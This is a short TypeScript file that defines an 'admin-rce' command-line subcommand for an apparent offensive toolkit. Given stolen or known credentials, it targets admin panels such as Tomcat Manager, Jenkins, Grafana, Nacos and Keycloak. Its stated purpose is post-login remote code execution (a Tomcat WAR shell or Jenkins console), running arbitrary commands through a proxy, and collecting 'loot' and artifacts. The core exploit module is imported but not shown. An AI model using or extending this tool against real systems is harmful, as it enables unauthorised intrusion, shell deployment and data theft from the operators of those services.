import { command } from "../../cli/shared.js";

export default command({ usage: "admin-rce <baseUrl> <panel> <user> <pass> <outdir> [--command id]", desc: "post-login exploit (Tomcat WAR shell/Jenkins console/loot)", run: async (ctx) => {    const { positional, flags, out, num, resolveProxy , oneOf} = ctx;
const [url, panel, user, pass, dir] = positional as [string, string, string, string, string, ...string[]];

const { exploitAdmin } = await import("../../domain/adminRce.js");
const r = await exploitAdmin({ baseUrl: url, panel: oneOf("admin-rce <baseUrl> <panel> <user> <pass> <outdir> [--command id]", ["tomcat-manager", "jenkins", "grafana", "nacos", "minio", "rabbitmq", "zabbix", "keycloak"], panel), user, pass, outputRoot: dir, proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), command: typeof flags.command === "string" ? flags.command : undefined, keep: flags.keep === true });
out({ panel: r.panel, authenticated: r.authenticated, actions: r.actions, loot: r.loot, artifacts: r.artifacts });
return r.authenticated ? 0 : 1;
} });
